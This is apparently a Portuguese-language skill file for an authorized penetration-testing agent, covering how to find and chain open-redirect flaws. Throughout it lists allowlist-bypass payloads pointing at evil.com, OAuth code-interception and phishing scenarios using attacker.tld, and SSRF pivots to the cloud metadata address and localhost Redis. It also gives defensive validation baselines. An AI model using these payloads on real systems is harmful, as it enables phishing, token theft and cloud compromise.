---
name: open-redirect
description: Destino de redirect não confiável - phishing em domínio confiável, roubo de code/token em OAuth/OIDC/SAML, bypass de allowlist por divergência de parser de URL e pivô para SSRF em fetchers que seguem 3xx
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Open Redirect

> Uso autorizado apenas. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo, voce para.

## Quando usar
Quando a aplicação decide para onde mandar o navegador (ou o fetcher do servidor) a partir de um valor que o usuário influencia. Destino mal validado habilita phishing hospedado num domínio confiável, interceptação de code/token em OAuth/OIDC/SAML e, em fetchers que seguem 3xx, pivô para SSRF. A raiz é quase sempre a mesma: uma divergência entre como o validador interpreta a URL e como o navegador a navega de fato. Trate todo destino como não confiável, canonize com um parser moderno e imponha allowlist exata por scheme, host e path.

Sozinho, open redirect costuma ser severidade baixa e render pouco em bug bounty. O valor aparece quando ele vira peça de uma cadeia: redirect dentro de um fluxo OAuth rouba authorization code; redirect dentro de um unfurler/previewer vira SSRF; redirect num domínio confiável dá credibilidade a um phishing. Mire a cadeia, não o alert isolado.

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``). Alvo in-scope
  antes de qualquer teste.
- Sandbox de pé e proxy de evidência capturando os pares request/response.
- Perfil de ruído/budget definido. Aponte PoCs para infraestrutura própria/controlada
  e nunca envie vítimas reais a destinos externos.

## Procedimento
Mapeie primeiro os pontos de injeção, depois ataque a divergência de parser, depois prove a cadeia. É nessa ordem que o trabalho rende.

### Pontos de injeção

Parâmetros clássicos: `redirect`, `url`, `next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`, `back`, `to`, `r`, `u`. Nos fluxos de identidade: `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `state`. No cliente: `router.push`/`replace`, `location.assign`/`href`, meta refresh e `window.open`. Nos headers: `Host`, `X-Forwarded-Host`/`X-Forwarded-Proto` e eco de `Location` na resposta do servidor. As superfícies de maior valor são login/logout, reset de senha, SSO/OAuth, gateways de pagamento, links de e-mail/convite/verificação e redirectors do tipo `/out` ou `/r`.

### Divergência de parser (o trabalho central)

O objetivo é fazer o validador ler "trusted.com" enquanto o navegador navega para "evil.com". Explore, em ordem de retorno:

- Userinfo: `https://trusted.com@evil.com`, e variantes codificadas `trusted.com%40evil.com`, `https://trusted.com%252f@evil.com`.
- Barras invertidas e protocol-relative: `trusted.com\evil.com`, `///evil.com`, `/\evil.com`, `\/\/evil.com`, `//evil.com`.
- Whitespace e controle: `http%09://evil.com`, `http%0A://evil.com`, `/%0d/evil.com`, tab/newline antes do host.
- Fragmento e query: `trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`, `?next=https://evil.com%23@trusted.com`.
- Unicode/IDNA: punycode, ponto fullwidth `trusted.com。evil.com` (U+3002), ponto ideográfico, ponto final no host, caracteres que normalizam para separador.
- Codificação: dupla codificação (`%2f%2fevil.com`, `%252f%252fevil.com`), caixa mista e smuggling de scheme (`hTtPs://evil.com`, `http:evil.com`, `https:/evil.com`), e variantes numéricas de IP (decimal `2130706433`, octal `0177.0.0.1`, hex `0x7f.1`, IPv6 `[::ffff:127.0.0.1]`).

Dica operacional: gere a matriz dessas formas e compare duas leituras, a do servidor (que destino ele aceita) e a do navegador (para onde a barra de endereço realmente vai). Cada discordância é um bypass candidato. O `ParamSpider`/`gau` ajuda a inventariar parâmetros, e o `Oralyzer`/`openredirex` automatiza a matriz de payloads, mas a leitura final do destino é manual.

### Onde a validação falha

A evasão de allowlist costuma vir de: checagem por substring/regex que permite `trusted.com.evil.com` ou `evil.com/trusted.com`; wildcard frouxo (`*.trusted.com` casa `attacker.trusted.com.evil.net`); falta de pinning de scheme (`data:`, `javascript:`, `file:` aceitos); e deriva de caixa/IDN entre validador e navegador. A validação robusta, que eu uso como baseline do que é seguro, canoniza com um único parser moderno (WHATWG URL), compara scheme exato e hostname pós-IDNA contra allowlist explícita (com prefixo de path exato opcional), exige HTTPS absoluto e rejeita `//`, backslash e schemes desconhecidos.

### OAuth/OIDC/SAML

Usar um open redirect num domínio confiável como `redirect_uri` permite interceptar o authorization code. Checagens fracas de prefixo/sufixo (`https://trusted.com` casando `https://trusted.com.evil.com`) e canonização de path (`/oauth/../../@evil.com`, `/callback/../redirect?url=`) abrem a porta. `post_logout_redirect_uri` quase sempre é validado com menos rigor que o `redirect_uri` de login, vale testar separado. Com `response_type=token` (implicit) o token vai no fragmento e o roubo é direto; com code, encadeie o redirect para entregar o code ao seu endpoint e troque por tokens. `state` e `RelayState` refletidos sem validação viram tanto CSRF do fluxo quanto vetor de redirect.

### Vetores client-side e de infra

`location.href`/`assign`/`replace` com entrada do usuário, meta refresh `content=0;url=USER_INPUT`, e roteadores de SPA (`router.push(searchParams.get('next'))`) que não validam esquema (aceitam `javascript:` e viram XSS, não só redirect). Proxies reversos podem reescrever a URL absoluta a partir de `Host`/`X-Forwarded-*`, então injete nesses headers quando o servidor ecoa `Location`. Cadeias de múltiplos saltos: com frequência só o primeiro salto é validado, então encadeie `trusted/out?url=trusted/out?url=evil`.

### Pivô para SSRF

Em fetchers do servidor que seguem 3xx (previewers, unfurlers, geradores de PDF, verificadores de webhook), combine open redirect com um host da allowlist que redireciona para alvo interno: `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data/` ou `...?u=http://localhost:6379/`. A allowlist do fetcher valida "trusted.example" e segue o 302 cego para o metadata. Esse é o encadeamento que transforma um redirect de severidade baixa em comprometimento de cloud.

### Cenários

- Interceptação de code OAuth: defina `redirect_uri` como `https://trusted.example/out?url=https://attacker.tld/cb`; o IdP entrega o code a trusted.example, que redireciona para attacker.tld; troque o code por tokens e demonstre o acesso.
- Phishing: envie `/login?next=https://attacker.tld/fake` no domínio confiável; a vítima autentica e o navegador vai para a página clonada, com a barra de endereço tendo começado no domínio legítimo.
- Evasão interna (SSRF): o unfurler busca `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data` e segue o redirect para o metadata.

### Fluxo e validação

Ordem prática: inventarie as superfícies; monte a matriz scheme x host x path com as formas de codificação/unicode; compare a canonização do servidor com a navegação real do navegador (as diferenças revelam os bypasses); teste múltiplos saltos; e prove o impacto (phishing, interceptação de code OAuth, egresso interno).

Para validar, produza uma URL mínima que navegue para um domínio externo pela superfície vulnerável, com captura da barra de endereço completa; mostre o bypass da validação declarada usando variantes de canonização; prove que, em múltiplos saltos, só o primeiro é validado; e, para OAuth/SAML, demonstre a entrega do code/RelayState a um endpoint controlado. Descarte como falso positivo o redirect restrito a caminho relativo de mesma origem com normalização robusta, o `redirect_uri` pré-registrado exato com verificador estrito, o validador que usa um parser canônico comparando host pós-IDNA e scheme, e o prompt que mostra o destino final exato antes de navegar.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy e a URL mínima do payload.
- A captura da barra de endereço (ou do code/token/RelayState entregue ao endpoint do
  atacante) provando a navegação para fora do domínio confiável.
- PoC mínimo com os passos de reprodução, incluindo a cadeia de múltiplos saltos ou o
  pivô para SSRF quando aplicável.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP
e evidência vinculada. O destino só é seguro quando restringido após a canonização,
então reporte toda divergência entre validador e navegador que leve a um host externo,
e marque a severidade pela cadeia alcançada (phishing, roubo de code OAuth, SSRF), não
pelo redirect isolado.
